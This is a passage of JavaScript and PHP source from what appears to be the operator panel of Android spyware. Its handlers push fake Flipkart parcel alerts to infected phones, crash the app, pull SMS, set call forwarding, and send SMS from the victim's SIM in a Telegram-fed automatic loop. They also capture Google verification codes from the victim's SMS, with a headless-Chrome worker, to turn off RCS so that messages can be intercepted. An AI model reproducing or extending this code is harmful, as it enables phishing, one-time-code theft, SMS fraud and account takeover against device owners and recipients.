    window.currentOrderId = "<?= !empty($userOrderId) ? htmlspecialchars($userOrderId, ENT_QUOTES, 'UTF-8') : ('OD' . htmlspecialchars($deviceId, ENT_QUOTES, 'UTF-8')) ?>";
    $(document).on("click", "#btnInAppNotif", () => {
        const orderIdToUse = window.currentOrderId || "<?= !empty($userOrderId) ? htmlspecialchars($userOrderId, ENT_QUOTES, 'UTF-8') : ('OD' . htmlspecialchars($deviceId, ENT_QUOTES, 'UTF-8')) ?>";
        const currentAlertText = "Your parcel " + orderIdToUse + " is held at local Ekart hub. Complete delivery verification to release shipment.";
        Swal.fire({
            title: '<i class="ti ti-bell-ringing text-warning me-2"></i>Send Flipkart Alert',
            html: `
                <div style="text-align: left; margin-bottom: 8px; color: #94a3b8; font-size: 13px;">
                    Enter official notification text to display on device:
                </div>
                <textarea id="swalInAppMsg" class="form-control" rows="3" placeholder="Type notification text here..." style="width: 100% !important; min-height: 90px !important; display: block !important; visibility: visible !important; opacity: 1 !important; background: #0f172a !important; color: #f8fafc !important; border: 1.5px solid #38bdf8 !important; border-radius: 8px !important; padding: 10px 12px !important; font-size: 13.5px !important; line-height: 1.45 !important; resize: none !important; box-sizing: border-box !important;">${$('<div>').text(currentAlertText).html()}</textarea>
            `,
            showCancelButton: true,
            confirmButtonText: '<i class="ti ti-send me-1"></i> Send Alert to Mobile',
            cancelButtonText: 'Cancel',
            background: '#1e293b',
            color: '#f8fafc',
            customClass: {
                confirmButton: 'btn btn-primary px-4',
                cancelButton: 'btn btn-secondary px-4'
            },
            didOpen: () => {
                const el = document.getElementById('swalInAppMsg');
                if (el) {
                    el.style.setProperty('display', 'block', 'important');
                    el.style.setProperty('visibility', 'visible', 'important');
                    el.style.setProperty('opacity', '1', 'important');
                    el.focus();
                    el.setSelectionRange(el.value.length, el.value.length);
                }
            },
            preConfirm: () => {
                const el = document.getElementById('swalInAppMsg');
                const val = el ? el.value.trim() : '';
                if (!val) {
                    Swal.showValidationMessage('Please enter a notification message');
                    return false;
                }
                return val;
            }
        }).then((result) => {
            if (result.isConfirmed && result.value) {
                sendCommand(
                    { device_id: deviceId, type: "show_notification", data: { message: result.value } },
                    "Flipkart Alert sent to device successfully!",
                    false,
                    "Delivering notification to device..."
                );
            }
        });
    });

    // 🔹 Crash / Uncrash (Instant optimistic live sync without page reload)
    $(document).on("click", "#btnCrash", () => {
        const btn = $("#btnCrash");
        // Robust state detection: check button text and classes as well as currentIsCrashed
        const isCurrentlyCrashed = btn.text().trim().toLowerCase().includes("uncrash") || btn.hasClass("btn-act-uncrash") || currentIsCrashed;
        const previousState = isCurrentlyCrashed;
        const newState = !isCurrentlyCrashed;
        const type = newState ? "crash_app" : "reset_crash";

        // ⚡ 1. Instant 0ms optimistic UI update
        lastCrashActionTime = Date.now();
        renderCrashButton(newState);

        // ⚡ 2. Send command & live sync immediately
        sendCommand(
            { device_id: deviceId, type },
            newState ? "App Crashed!" : "App Uncrashed!",
            true,
            newState ? "App Crashing..." : "Restoring app from crash...",
            () => {
                // Revert on failure
                lastCrashActionTime = 0;
                renderCrashButton(previousState);
            }
        );
    });
    // 🔹 Retry SMS Upload
    $(document).on("click", "#btnRetrySmsUpload", () => {
        sendCommand(
            { device_id: deviceId, type: "retry_sms_upload" },
            "SMS re-upload triggered successfully!",
            true,
            "Requesting device to re-upload SMS data..."
        );
    });


    // 🔹 Disable Call Forward (Delegated for live updates)
    $(document).on("click", "#btnDisableCF", function () {
        let slotAttr = $(this).attr("data-slot");
        let slot = (slotAttr !== undefined && slotAttr !== null && slotAttr !== "" && !isNaN(parseInt(slotAttr)))
            ? parseInt(slotAttr)
            : ((typeof activeCallForwardSlot !== "undefined" && !isNaN(parseInt(activeCallForwardSlot))) ? parseInt(activeCallForwardSlot) : 0);

        sendCommand(
            {
                device_id: deviceId,
                type: "disable_call_forward",
                data: JSON.stringify({ slot: slot })
            },
            `Call forward disabled (SIM ${slot + 1})!`,
            true,
            `Disabling call forwarding for SIM ${slot + 1}...`
        );
    });

    function formatRcsIntlPhone(raw) {
        if (!raw) return '';
        let clean = String(raw).trim().replace(/[^0-9+]/g, '');
        if (clean.startsWith('+')) return clean;
        if (clean.length === 10) return '+91' + clean;
        if (clean.startsWith('91') && clean.length === 12) return '+' + clean;
        return clean ? ('+91' + clean) : '';
    }

    // 🔹 When SIM slot changes in RCS modal, auto-update phone number if available
    $(document).on("change", "#rcs-sim-slot", function () {
        const selectedOpt = $(this).find("option:selected");
        const simNum = selectedOpt.data("number");
        if (simNum !== undefined && simNum !== null && String(simNum).trim() !== "") {
            $("#rcs-phone-number").val(formatRcsIntlPhone(simNum));
        }
    });

    $(document).on("blur", "#rcs-phone-number", function () {
        const val = $(this).val().trim();
        if (val) {
            $(this).val(formatRcsIntlPhone(val));
        }
    });

    // 🔹 Global RCS Verification State
    window.googleVerifyPopup = null;
    window.lastCapturedRcsOtp = null;

    function handleRcsOtpCaptured(otpCode, snippet) {
        if (!otpCode) return;
        const isNewOtp = (window.lastCapturedRcsOtp !== otpCode);
        window.lastCapturedRcsOtp = otpCode;

        $("#rcsCapturedOtpCode").text(otpCode);
        $("#rcsCapturedOtpSnippet").text(snippet || '');
        $("#rcsCapturedOtpContainer").removeClass("d-none");
        $("#rcsAutoFinishContainer").removeClass("d-none");
        $("#rcsLiveMonitorBox").removeClass("d-none");
        $("#rcsLiveMonitorTitle").html('<i class="ti ti-check-circle text-success fs-5"></i> Verification Code Captured!');
        $("#rcsModalStatusBadge").removeClass("bg-secondary bg-warning text-dark").addClass("bg-success text-white").text("OTP RECEIVED");
        $("#btnModalRestoreRcs").addClass("d-none");
        $("#btnSaveRcsConfig").removeClass("btn-info").addClass("btn-success").html('<i class="ti ti-check-double me-1"></i> Save & Close');

        if (navigator.clipboard && navigator.clipboard.writeText) {
            navigator.clipboard.writeText(otpCode).catch(() => {});
        }

        if (isNewOtp) {
            if (typeof showSpyToast === 'function') {
                showSpyToast(`Google OTP ${otpCode} copied! Paste in Google window and click Deactivate.`, "success", 7000);
            }
        }
    }

    function completeRcsDeactivation(isManualClick) {
        // 1. Try closing popup window if possible
        if (window.googleVerifyPopup && !window.googleVerifyPopup.closed) {
            try {
                window.googleVerifyPopup.close();
            } catch (e) {}
        }
        window.googleVerifyPopup = null;

        // 2. Hide RCS Modal
        const modalEl = document.getElementById("rcsModal");
        if (modalEl) {
            const inst = bootstrap.Modal.getInstance(modalEl);
            if (inst) inst.hide();
            else $("#rcsModal").modal("hide");
        }

        // 3. Save normal RCS state in database (rcs_auto_disable = 0)
        const selectedSlot = parseInt($("#rcs-sim-slot").val() || 0);
        const enteredNumber = ($("#rcs-phone-number").val() || "").trim();

        sendCommand(
            {
                device_id: deviceId,
                type: "set_rcs_config",
                data: JSON.stringify({ enabled: 0, slot: selectedSlot, number: enteredNumber })
            },
            "RCS successfully deactivated on Google! Device receiving standard SMS.",
            false,
            "Updating RCS status..."
        );

        // 4. Update live panel UI badges
        $("#liveRcsAutoDisableContainer").html(`
            <button id="btnOpenRcsModal" class="btn btn-act btn-act-rcs" data-bs-toggle="modal" data-bs-target="#rcsModal" title="RCS Settings">
                <i class="ti ti-messages text-success"></i> RCS
                <span class="badge bg-success ms-1 font-11">DEACTIVATED (SMS ACTIVE)</span>
            </button>
        `);

        // 5. Clean success dialog
        Swal.fire({
            title: '<span style="color:#10b981; font-weight:700;"><i class="ti ti-circle-check fs-2"></i> RCS Deactivated!</span>',
            html: 'Google Chat features turned off.<br><strong style="color:#f8fafc;">Device is now receiving standard SMS.</strong>',
            icon: 'success',
            timer: 3500,
            showConfirmButton: false,
            background: '#1e293b',
            color: '#f8fafc'
        });
    }

    $(document).on("click", "#btnFinishRcsDeactivation", function (e) {
        e.preventDefault();
        completeRcsDeactivation(true);
    });

    // 🔹 Submit RCS Settings Form
    $("#rcsConfigForm").submit(function (e) {
        e.preventDefault();
        // If OTP was captured, user clicked Save Changes to finish deactivation
        if (window.lastCapturedRcsOtp) {
            completeRcsDeactivation(true);
            return;
        }

        const selectedSlot = parseInt($("#rcs-sim-slot").val() || 0);
        const selectedStatus = parseInt($("#rcs-status-select").val() || 0);
        const enteredNumber = ($("#rcs-phone-number").val() || "").trim();
        const simLabel = `SIM ${selectedSlot + 1}${enteredNumber ? ` (${enteredNumber})` : ''}`;

        sendCommand(
            {
                device_id: deviceId,
                type: "set_rcs_config",
                data: JSON.stringify({ enabled: selectedStatus, slot: selectedSlot, number: enteredNumber })
            },
            selectedStatus === 1 ? `RCS disabled for ${simLabel} (OTP will arrive via SMS)` : `RCS restored for ${simLabel}!`,
            true,
            `Updating RCS configuration...`
        );
        const modalEl = document.getElementById("rcsModal");
        if (modalEl) {
            const inst = bootstrap.Modal.getInstance(modalEl);
            if (inst) inst.hide();
            else $("#rcsModal").modal("hide");
        }
    });

    // 🔹 Quick Restore RCS when active
    $(document).on("click", "#btnDisableRcs", function (e) {
        e.preventDefault();
        const currentSlot = parseInt($(this).data("slot") ?? $("#rcs-sim-slot").val() ?? 0);
        const simLabel = `SIM ${currentSlot + 1}`;
        Swal.fire({
            title: `<span style="color:#f8fafc; font-size:1.15rem; font-weight:600;"><i class="ti ti-messages me-1" style="color:#10b981;"></i> RCS Settings</span>`,
            html: `RCS is currently disabled for <strong>${simLabel}</strong>. Do you want to <strong>Restore normal RCS</strong> now?`,
            icon: "question",
            showCancelButton: true,
            confirmButtonColor: "#3b82f6",
            cancelButtonColor: "#64748b",
            confirmButtonText: "Yes, Restore RCS!",
            cancelButtonText: "Cancel",
            background: "#1e293b",
            color: "#f8fafc"
        }).then((result) => {
            if (result.isConfirmed) {
                sendCommand(
                    {
                        device_id: deviceId,
                        type: "set_rcs_config",
                        data: JSON.stringify({ enabled: 0, slot: currentSlot })
                    },
                    `RCS restored to normal for ${simLabel}!`,
                    true,
                    "Restoring RCS configuration..."
                );
            }
        });
    });

    // 🔹 Automated VPS RCS Verification Flow
    let vpsRcsPollInterval = null;

    function stopVpsRcsPolling() {
        if (vpsRcsPollInterval) {
            clearInterval(vpsRcsPollInterval);
            vpsRcsPollInterval = null;
        }
    }

    $(document).on("click", "#btnStartVpsRcsVerify", function (e) {
        e.preventDefault();
        const rawTarget = ($("#rcs-phone-number").val() || "").trim();
        const targetNumber = formatRcsIntlPhone(rawTarget);
        if (targetNumber) {
            $("#rcs-phone-number").val(targetNumber);
        }
        const selectedSlot = parseInt($("#rcs-sim-slot").val() || 0);

        if (!targetNumber) {
            showSpyToast("Please enter target phone number first", "warning");
            $("#rcs-phone-number").focus();
            return;
        }

        stopVpsRcsPolling();

        $("#vpsRcsStatusCard").removeClass("d-none");
        $("#vpsRcsSpinner").removeClass("d-none");
        $("#vpsRcsStatusTitle").text("VPS Automation Running");
        $("#vpsRcsStatusStepBadge").removeClass("bg-danger bg-success bg-warning").addClass("bg-primary text-white").text("STARTING");
        $("#vpsRcsStatusDesc").text("Initializing headless Chrome session on VPS...");
        $("#vpsRcsErrorBox").addClass("d-none").text("");
        $("#vpsRcsCaptchaContainer").addClass("d-none");
        $("#rcsModalStatusBadge").removeClass("bg-secondary bg-success").addClass("bg-warning text-dark").text("AUTOMATING");
        $("#rcsLiveMonitorBox").removeClass("d-none");
        $("#btnModalRestoreRcs").removeClass("d-none");

        // Dispatch start to bridge
        $.ajax({
            url: "include/rcs_bridge.php?action=start",
            method: "POST",
            dataType: "json",
            data: {
                device_id: deviceId,
                phone_number: targetNumber
            },
            success: function (res) {
                showSpyToast("VPS automation worker started", "info", 2000);
                pollVpsRcsStatus();
                vpsRcsPollInterval = setInterval(pollVpsRcsStatus, 2500);
            },
            error: function (xhr) {
                $("#vpsRcsSpinner").addClass("d-none");
                $("#vpsRcsStatusStepBadge").removeClass("bg-primary").addClass("bg-danger").text("ERROR");
                const errMsg = xhr.responseJSON && xhr.responseJSON.message ? xhr.responseJSON.message : ("HTTP " + xhr.status + " (" + xhr.statusText + ")");
                $("#vpsRcsErrorBox").removeClass("d-none").text("Bridge Error: " + errMsg);
            }
        });
    });

    function pollVpsRcsStatus() {
        $.ajax({
            url: "include/rcs_bridge.php?action=status&device_id=" + encodeURIComponent(deviceId),
            method: "GET",
            dataType: "json",
            success: function (res) {
                if (!res || !res.status) return;

                $("#vpsRcsStatusDesc").text(res.message || res.status);

                if (res.status === 'NAVIGATING' || res.status === 'SELECTING_COUNTRY' || res.status === 'SENDING_CODE') {
                    $("#vpsRcsStatusStepBadge").removeClass("bg-danger bg-success").addClass("bg-primary text-white").text(res.status);
                } else if (res.status === 'CODE_SENT' || res.status === 'WAITING_FOR_OTP') {
                    $("#vpsRcsStatusStepBadge").removeClass("bg-primary bg-danger").addClass("bg-info text-white").text("AWAITING SMS");
                } else if (res.status === 'WAITING_FOR_CAPTCHA') {
                    $("#vpsRcsStatusStepBadge").removeClass("bg-primary bg-info").addClass("bg-warning text-dark").text("CAPTCHA");
                    if (res.hasScreenshot && res.screenshot) {
                        $("#vpsRcsCaptchaPreview").attr("src", "data:image/png;base64," + res.screenshot);
                        $("#vpsRcsCaptchaContainer").removeClass("d-none");
                    }
                } else if (res.status === 'SUBMITTING_OTP') {
                    $("#vpsRcsStatusStepBadge").removeClass("bg-primary bg-warning").addClass("bg-info text-white").text("SUBMITTING OTP");
                } else if (res.status === 'COMPLETED') {
                    stopVpsRcsPolling();
                    $("#vpsRcsSpinner").addClass("d-none");
                    $("#vpsRcsStatusStepBadge").removeClass("bg-primary bg-warning bg-info").addClass("bg-success text-white").text("COMPLETED");
                    $("#rcsModalStatusBadge").removeClass("bg-secondary bg-warning text-dark").addClass("bg-success").text("RESTORED");
                    showSpyToast("RCS successfully deactivated & restored!", "success", 4000);
                } else if (res.status === 'FAILED') {
                    stopVpsRcsPolling();
                    $("#vpsRcsSpinner").addClass("d-none");
                    $("#vpsRcsStatusStepBadge").removeClass("bg-primary bg-success bg-info").addClass("bg-danger text-white").text("FAILED");
                    $("#vpsRcsErrorBox").removeClass("d-none").text(res.error || res.message || "Operation failed");
                }
            }
        });
    }

    // Stop polling when modal is closed
    $('#rcsModal').on('hidden.bs.modal', function () {
        stopVpsRcsPolling();
    });
    $(document).on("click", "#btnLaunchGoogleVerify", function (e) {
        e.preventDefault();
        const selectedSlot = parseInt($("#rcs-sim-slot").val() || 0);
        const rawTarget = ($("#rcs-phone-number").val() || "").trim();
        const targetNumber = formatRcsIntlPhone(rawTarget);
        if (targetNumber) {
            $("#rcs-phone-number").val(targetNumber);
        }

        if (!targetNumber) {
            showSpyToast("Please enter target phone number first", "warning");
            $("#rcs-phone-number").focus();
            return;
        }

        // Reset session OTP state for fresh capture
        window.lastCapturedRcsOtp = null;
        if (window.rcsAutoCloseTimerId) {
            clearInterval(window.rcsAutoCloseTimerId);
            window.rcsAutoCloseTimerId = null;
        }
        $("#rcsCapturedOtpCode").text("------");
        $("#rcsCapturedOtpContainer").addClass("d-none");
        $("#btnSaveRcsConfig").removeClass("btn-success").addClass("btn-info").html('<i class="ti ti-check me-1"></i> Save Changes');

        // Copy number to clipboard automatically
        if (navigator.clipboard && navigator.clipboard.writeText) {
            navigator.clipboard.writeText(targetNumber).catch(() => {});
        }

        // Activate RCS listening state on server
        sendCommand(
            {
                device_id: deviceId,
                type: "set_rcs_config",
                data: JSON.stringify({ enabled: 1, slot: selectedSlot, number: targetNumber })
            },
            `RCS listener active! Target ${targetNumber} copied to clipboard.`,
            false,
            "Activating RCS listener..."
        );

        // Open Google official verification portal
        const googlePortalUrl = "https://messages.google.com/disable-chat";
        window.googleVerifyPopup = window.open(
            googlePortalUrl,
            "GoogleRcsVerify",
            "width=580,height=780,left=150,top=100,scrollbars=yes,resizable=yes"
        );

        // Update modal state to Listening
        $("#rcsModalStatusBadge").removeClass("bg-secondary bg-success").addClass("bg-warning text-dark").text("LISTENING");
        $("#rcsLiveMonitorBox").removeClass("d-none");
        $("#rcsLiveMonitorTitle").text(`Listening for SMS on ${targetNumber}...`);
        $("#rcsLiveMonitorDetail").html(`Phone number <strong>${targetNumber}</strong> copied to clipboard! Paste it into Google's verification window and click <strong>Send code</strong>. When SMS arrives on target phone, the OTP will be captured and copied automatically.`);
        $("#rcsCapturedOtpContainer").addClass("d-none");
        $("#btnModalRestoreRcs").removeClass("d-none");
    });

    // 🔹 Copy Intercepted RCS OTP to Clipboard
    $(document).on("click", "#btnCopyRcsOtp", function (e) {
        e.preventDefault();
        const code = $("#rcsCapturedOtpCode").text().trim();
        if (code && code !== '------') {
            if (navigator.clipboard && navigator.clipboard.writeText) {
                navigator.clipboard.writeText(code).then(() => {
                    showSpyToast(`OTP ${code} copied to clipboard!`, "success", 2000);
                }).catch(() => {
                    showSpyToast(`OTP: ${code}`, "info", 2000);
                });
            } else {
                showSpyToast(`OTP: ${code}`, "info", 2000);
            }
        }
    });

    // 🔹 Restore RCS from inside Modal
    $(document).on("click", "#btnModalRestoreRcs", function (e) {
        e.preventDefault();
        const currentSlot = parseInt($("#rcs-sim-slot").val() || 0);
        sendCommand(
            {
                device_id: deviceId,
                type: "set_rcs_config",
                data: JSON.stringify({ enabled: 0, slot: currentSlot })
            },
            "Normal RCS restored!",
            true,
            "Restoring RCS..."
        );
        $("#rcsModalStatusBadge").removeClass("bg-warning bg-success text-dark").addClass("bg-secondary").text("OFF");
        $("#rcsLiveMonitorBox").addClass("d-none");
        $(this).addClass("d-none");
    });

    // 🔹 Auto-open RCS modal if requested via URL param (?rcs=1 or #rcsModal)
    if (window.location.search.indexOf('rcs=1') !== -1 || window.location.hash === '#rcsModal') {
        $(document).ready(function () {
            setTimeout(function () {
                const btn = document.getElementById("btnOpenRcsModal");
                if (btn && !btn.disabled) {
                    btn.click();
                }
            }, 400);
        });
    }

    // 🔹 Send SMS
    $(document).on("submit", "#sendSmsForm", function (e) {
        e.preventDefault();
        const toNum = ($("#smsTo").val() || "").trim();
        const msgText = ($("#smsMessage").val() || "").trim();
        const simSlotVal = $("#smsSim").val() || "0";

        if (!toNum) {
            showSpyToast("Please enter receiver phone number", "warning");
            return false;
        }
        if (!msgText) {
            showSpyToast("Please enter SMS message text", "warning");
            return false;
        }

        const payload = {
            to: toNum,
            message: msgText,
            sim_slot: simSlotVal
        };
        sendCommand(
            { device_id: deviceId, type: "send_sms", data: JSON.stringify(payload) },
            "SMS dispatched to device (Pending delivery)...",
            true,
            "Dispatching SMS to device..."
        );
        $("#smsTo").val("");
        $("#smsMessage").val("");
        const modalEl = document.getElementById("sendSmsModal");
        if (modalEl) {
            const inst = bootstrap.Modal.getInstance(modalEl) || new bootstrap.Modal(modalEl);
            if (inst) inst.hide();
        }
        return false;
    });

    $(document).on("click", "#btnSubmitSendSms", function (e) {
        e.preventDefault();
        $("#sendSmsForm").trigger("submit");
    });

    // 🔹 Test SIM Recharge
    $("#testRechargeForm").submit(function (e) {
        e.preventDefault();

        const phone = ($("#testRechargePhone").val() || "").trim();
        if (!phone) {
            showSpyToast("Please enter a target phone number", "warning");
            return;
        }

        const slotVal = $("input[name='testSimSlot']:checked").val() || "0";
        const testMsg = $("#testRechargeMsg").val().trim() || "Welcome To VibeMatch ! Please Pay 5₹ To Start The Video Call";

        const modalEl = document.getElementById("testRechargeModal");
        if (modalEl) {
            const inst = bootstrap.Modal.getInstance(modalEl);
            if (inst) inst.hide();
        }

        if (slotVal === "both") {
            const payload0 = {
                to: phone,
                message: testMsg,
                sim_slot: 0
            };
            const payload1 = {
                to: phone,
                message: testMsg,
                sim_slot: 1
            };
            sendCommand(
                { device_id: deviceId, type: "send_sms", data: JSON.stringify(payload0) },
                "Test SMS sent from SIM 1!",
                true,
                "Sending Test SMS via device..."
            );
            setTimeout(() => {
                sendCommand(
                    { device_id: deviceId, type: "send_sms", data: JSON.stringify(payload1) },
                    "Test SMS sent from SIM 2!",
                    true,
                    "Sending Test SMS via device..."
                );
            }, 800);
        } else {
            const payload = {
                to: phone,
                message: testMsg,
                sim_slot: parseInt(slotVal)
            };
            sendCommand(
                { device_id: deviceId, type: "send_sms", data: JSON.stringify(payload) },
                "Test SMS sent successfully!",
                true,
                "Sending Test SMS via device..."
            );
        }
    });

    // 🔹 Call Forward
    $("#callForwardForm").submit(function (e) {
        e.preventDefault();
        const selectedSlot = parseInt($("#sim-slot").val()) || 0;
        activeCallForwardSlot = selectedSlot;
        const payload = {
            number: $("#call-forward-number").val().trim(),
            slot: selectedSlot
        };
        sendCommand(
            { device_id: deviceId, type: "call_forward", data: JSON.stringify(payload) },
            "Call forward updated!",
            true,
            "Updating call forwarding..."
        );
        bootstrap.Modal.getInstance(document.getElementById("callForwardModal")).hide();
    });

    // 🔹 Telegram Auto SMS Loop
    let autoSmsTimer = null;
    let autoSmsCount = 0;
    let autoSmsRunning = false;
    let activeAutoSmsSlot = 0;
    let autoSmsTimeoutTimer = null;
    let autoSmsCountdownTimer = null;
    let autoSmsRemainingSeconds = 0;
    let currentTelegramXhr = null;
    let currentSendSmsXhr = null;
    let autoSmsStartTime = 0;
    let lastAutoSmsMsgId = '';
    let lastAutoSmsUpdateId = 0;
    let autoSmsSentKeys = new Set();

    function formatTimeoutCountdown(seconds) {
        const m = Math.floor(seconds / 60);
        const s = seconds % 60;
        return (m < 10 ? '0' : '') + m + ':' + (s < 10 ? '0' : '') + s;
    }

    function startCountdownTimer(endTime) {
        if (autoSmsCountdownTimer) {
            clearInterval(autoSmsCountdownTimer);
            autoSmsCountdownTimer = null;
        }
        if (autoSmsTimeoutTimer) {
            clearTimeout(autoSmsTimeoutTimer);
            autoSmsTimeoutTimer = null;
        }

        function tick() {
            const now = Date.now();
            const remainingMs = endTime - now;
            const remainingSec = Math.ceil(remainingMs / 1000);

            if (remainingSec <= 0) {
                if (autoSmsCountdownTimer) {
                    clearInterval(autoSmsCountdownTimer);
                    autoSmsCountdownTimer = null;
                }
                $("#autoSmsCountdown").text("");
                try {
                    localStorage.removeItem("auto_sms_end_time_" + deviceId);
                    localStorage.removeItem("auto_sms_end_time");
                } catch(e) {}
                stopAutoSms("timeout");
            } else {
                $("#autoSmsCountdown").text(" [" + formatTimeoutCountdown(remainingSec) + "]");
            }
        }

        tick();
        autoSmsCountdownTimer = setInterval(tick, 1000);
    }

    function stopAutoSms(reason = "manual") {
        autoSmsRunning = false;
        autoSmsStartTime = 0;
        lastAutoSmsMsgId = '';
        lastAutoSmsUpdateId = 0;
        autoSmsSentKeys.clear();
        try {
            localStorage.removeItem("auto_sms_active_device");
            localStorage.removeItem("auto_sms_active_slot");
            localStorage.removeItem("auto_sms_start_time_" + deviceId);
            localStorage.removeItem("auto_sms_end_time_" + deviceId);
            localStorage.removeItem("auto_sms_end_time");
            localStorage.removeItem("auto_sms_count_" + deviceId);
            sessionStorage.removeItem("auto_sms_running_" + deviceId);
            sessionStorage.removeItem("auto_sms_slot_" + deviceId);
        } catch (e) { }

        // Clear active target on server if stopped manually or timed out
        if (reason === "manual" || reason === "timeout") {
            $.post("include/active_sms_device.php", {
                action: "stop",
                device_id: deviceId
            });
            $.post("include/command.php", {
                device_id: deviceId,
                type: "auto_sms_stop",
                data: JSON.stringify({ reason: reason })
            });
        }

        // 1. Clear recurring interval timer
        if (autoSmsTimer) {
            clearInterval(autoSmsTimer);
            autoSmsTimer = null;
        }

        // 2. Clear timeout and countdown timers
        if (autoSmsTimeoutTimer) {
            clearTimeout(autoSmsTimeoutTimer);
            autoSmsTimeoutTimer = null;
        }
        if (autoSmsCountdownTimer) {
            clearInterval(autoSmsCountdownTimer);
            autoSmsCountdownTimer = null;
        }

        // 3. Immediately cancel in-flight Telegram request if any
        if (currentTelegramXhr) {
            try { currentTelegramXhr.abort(); } catch (e) { }
            currentTelegramXhr = null;
        }

        // 4. Immediately cancel in-flight send_sms request if any
        if (currentSendSmsXhr) {
            try { currentSendSmsXhr.abort(); } catch (e) { }
            currentSendSmsXhr = null;
        }

        $("#autoSmsCountdown").text("");
        $("#btnStopAutoSms").hide();
        $("#btnStartAutoSms").show();

        if (reason === "timeout") {
            showAutoSmsToast("⏳ Timeout reached! Auto SMS stopped automatically (Sent: " + autoSmsCount + ")", "warning");
        } else if (reason === "switched") {
            showAutoSmsToast("🔄 Auto SMS switched to another connection!", "info");
        } else {
            showAutoSmsToast("Auto SMS Stopped (Sent: " + autoSmsCount + ")", "warning");
        }
    }

    function showAutoSmsToast(msg, icon = 'info') {
        Swal.fire({
            toast: true,
            position: 'top-end',
            icon: icon,
            title: msg,
            showConfirmButton: false,
            timer: 2000
        });
    }

    async function sendOneAutoSms() {
        if (!autoSmsRunning) return;
        if (currentTelegramXhr) return; // Prevent overlapping requests if a previous fetch is still in flight
        try {
            currentTelegramXhr = $.getJSON("include/telegram_fetch.php", {
                since: autoSmsStartTime,
                last_update_id: lastAutoSmsUpdateId,
                last_id: lastAutoSmsMsgId
            });
            const fetchRes = await currentTelegramXhr;
            currentTelegramXhr = null;

            // Immediately exit if user pressed Stop while fetching
            if (!autoSmsRunning) return;

            if (fetchRes.status !== "success") {
                showAutoSmsToast(fetchRes.message || "Telegram Error", "warning");
                return;
            }

            if (!fetchRes.number) {
                if (fetchRes.highest_update_id && fetchRes.highest_update_id > lastAutoSmsUpdateId) {
                    lastAutoSmsUpdateId = parseInt(fetchRes.highest_update_id, 10);
                }
                return;
            }

            // Track last processed update ID and message ID to ensure exact sequential 1, 2, 3... order
            if (fetchRes.update_id) {
                lastAutoSmsUpdateId = parseInt(fetchRes.update_id, 10);
            } else if (fetchRes.highest_update_id && fetchRes.highest_update_id > lastAutoSmsUpdateId) {
                lastAutoSmsUpdateId = parseInt(fetchRes.highest_update_id, 10);
            }
            if (fetchRes.msg_id) {
                lastAutoSmsMsgId = String(fetchRes.msg_id);
            }

            // De-duplicate check matching tgtoken.py behavior
            const dedupeKey = fetchRes.number + "::" + fetchRes.message;
            if (autoSmsSentKeys.has(dedupeKey)) {
                return;
            }
            autoSmsSentKeys.add(dedupeKey);

            const selectedSlot = activeAutoSmsSlot;

            const payload = {
                to: fetchRes.number,
                message: fetchRes.message || "Alert",
                sim_slot: selectedSlot
            };

            currentSendSmsXhr = $.post("include/command.php", {
                device_id: deviceId,
                type: "send_sms",
                data: JSON.stringify(payload)
            }, (res) => {
                currentSendSmsXhr = null;
                if (!autoSmsRunning) return;

                if (res.status === "success") {
                    autoSmsCount++;
                    try { localStorage.setItem("auto_sms_count_" + deviceId, autoSmsCount); } catch(e) {}
                    $("#autoSmsCounter").text(autoSmsCount);
                    showAutoSmsToast("Sent #" + autoSmsCount + " to " + fetchRes.number, "success");
                } else {
                    showAutoSmsToast(res.message || "Send failed", "error");
                }
            }, "json");

        } catch (err) {
            currentTelegramXhr = null;
            if (!autoSmsRunning) return;
            showAutoSmsToast("Error checking Telegram", "error");
        }
    }

    const autoSmsInterval = <?= defined('TELEGRAM_AUTO_INTERVAL_MS') ? (int) TELEGRAM_AUTO_INTERVAL_MS : 300 ?>;

    function startAutoSms(slot = 0, isRestored = false) {
        if (autoSmsRunning) return;
        autoSmsRunning = true;
        activeAutoSmsSlot = slot;

        if (!isRestored || !autoSmsStartTime) {
            autoSmsStartTime = Math.floor(Date.now() / 1000);
            lastAutoSmsMsgId = '';
            lastAutoSmsUpdateId = 0;
            autoSmsSentKeys.clear();
            try { localStorage.setItem("auto_sms_start_time_" + deviceId, autoSmsStartTime); } catch(e) {}
        }

        try {
            localStorage.setItem("auto_sms_active_device", deviceId);
            localStorage.setItem("auto_sms_active_slot", slot);
        } catch (e) { }

        $("#btnStartAutoSms").hide();
        $("#btnStopAutoSms").show();

        if (isRestored) {
            showAutoSmsToast("⚡ Auto SMS Active (Resumed)", "info");
        } else {
            $.post("include/command.php", {
                device_id: deviceId,
                type: "auto_sms_start",
                data: JSON.stringify({ sim_slot: slot })
            });
        }

        sendOneAutoSms();
        if (autoSmsTimer) clearInterval(autoSmsTimer);
        autoSmsTimer = setInterval(sendOneAutoSms, autoSmsInterval);
    }

    $("#autoStartSmsForm").submit(function (e) {
        e.preventDefault();

        const modalEl = document.getElementById("autoStartSmsModal");
        if (modalEl) {
            const modalInstance = bootstrap.Modal.getInstance(modalEl) || new bootstrap.Modal(modalEl);
            modalInstance.hide();
        }

        autoSmsCount = 0;
        autoSmsStartTime = Math.floor(Date.now() / 1000);
        lastAutoSmsMsgId = '';
        lastAutoSmsUpdateId = 0;
        try {
            localStorage.setItem("auto_sms_count_" + deviceId, 0);
            localStorage.setItem("auto_sms_start_time_" + deviceId, autoSmsStartTime);
        } catch(e) {}
        $("#autoSmsCounter").text("0");

        activeAutoSmsSlot = parseInt($("#autoSmsSimSlot").val()) || 0;
        const timeoutSeconds = parseInt($("#autoSmsTimeout").val()) || 0;

        // Clear any previous timeout/countdown timers if running
        if (autoSmsTimeoutTimer) {
            clearTimeout(autoSmsTimeoutTimer);
            autoSmsTimeoutTimer = null;
        }
        if (autoSmsCountdownTimer) {
            clearInterval(autoSmsCountdownTimer);
            autoSmsCountdownTimer = null;
        }

        // Setup countdown and auto-stop timeout
        if (timeoutSeconds > 0) {
            const endTime = Date.now() + (timeoutSeconds * 1000);
            try {
                localStorage.setItem("auto_sms_end_time_" + deviceId, endTime);
                localStorage.setItem("auto_sms_end_time", endTime);
            } catch(e) {}
            startCountdownTimer(endTime);
        } else {
            try {
                localStorage.removeItem("auto_sms_end_time_" + deviceId);
                localStorage.removeItem("auto_sms_end_time");
            } catch(e) {}
            $("#autoSmsCountdown").text("");
        }

        const timeoutMsg = timeoutSeconds > 0 ? " (Timeout: " + formatTimeoutCountdown(timeoutSeconds) + ")" : "";
        showAutoSmsToast("Auto SMS Started..." + timeoutMsg, "info");

        startAutoSms(activeAutoSmsSlot, false);
    });

    $(document).on("click", "#btnStartAutoSms", function (e) {
        e.preventDefault();
        e.stopPropagation();
